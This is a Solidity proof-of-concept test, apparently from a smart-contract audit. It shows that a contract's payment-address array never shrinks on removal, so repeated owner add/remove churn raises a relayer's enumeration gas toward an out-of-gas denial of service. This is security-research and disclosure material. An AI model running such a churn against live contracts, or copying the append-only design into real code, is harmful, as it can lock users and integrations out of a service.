// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_9007_L07b2_r3 is ExhibitHarness {
    address internal constant RELAYER = address(0xB0B);

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_admin_action", 1);
        _impact("broken_invariant", 1);

        // Role switch: the enumeration victim is a relayer/integration account
        // (not the owner) that depends on getPaymentAddresses() for token discovery.
        _victim(RELAYER);

        uint256 beforeLen = blueprint.getPaymentAddresses().length;
        uint256 gasBefore = _relayerGasGetPaymentAddresses();

        // Owner churn: add then remove distinct addresses. Removal only flips
        // paymentAddressEnableMp and never shrinks the append-only array.
        for (uint256 i = 0; i < 5; i++) {
            address p = address(uint160(0x1000 + i));
            blueprint.addPaymentAddress(p);
            blueprint.removePaymentAddress(p);
        }

        uint256 afterLen = blueprint.getPaymentAddresses().length;
        uint256 gasAfter = _relayerGasGetPaymentAddresses();

        // Invariant broken: array length grows monotonically on add/remove churn,
        // even though every churned entry is disabled and unusable.
        assertEq(afterLen, beforeLen + 5, "array did not grow monotonically on add/remove churn");

        // The relayer's enumeration cost grows monotonically with retained
        // disabled entries: unbounded growth => permanent out-of-gas DoS.
        assertGt(gasAfter, gasBefore, "getPaymentAddresses gas did not grow");
        uint256 perEntry = (gasAfter - gasBefore) / 5;
        assertGt(perEntry, 0, "retained entries cost no gas");
        // Extrapolation: entries needed to exceed a 30M gas block limit.
        uint256 blockLimit = 30_000_000;
        uint256 fatalEntries = blockLimit / perEntry;
        assertGt(fatalEntries, 0, "no fatal entry count exists");
        // Sanity: the fatal count is reachable by ordinary owner operation
        // (each add is a single cheap owner call, no other precondition).
        assertTrue(fatalEntries < 1_000_000, "fatal size unreachable in practice");

        // The removed address is still served to the relayer by the enumeration...
        address[] memory list = blueprint.getPaymentAddresses();
        assertEq(list[beforeLen], address(uint160(0x1000)), "removed address not retained");
        // ...even though it is disabled, so the relayer is forced to pay gas for
        // (and filter out) permanently dead entries.
        assertFalse(
            blueprint.paymentAddressEnableMp(address(uint160(0x1000))),
            "removed address should be disabled"
        );
    }

    function _relayerGasGetPaymentAddresses() private view returns (uint256 g) {
        vm.prank(RELAYER);
        uint256 start = gasleft();
        blueprint.getPaymentAddresses();
        g = start - gasleft();
    }
}
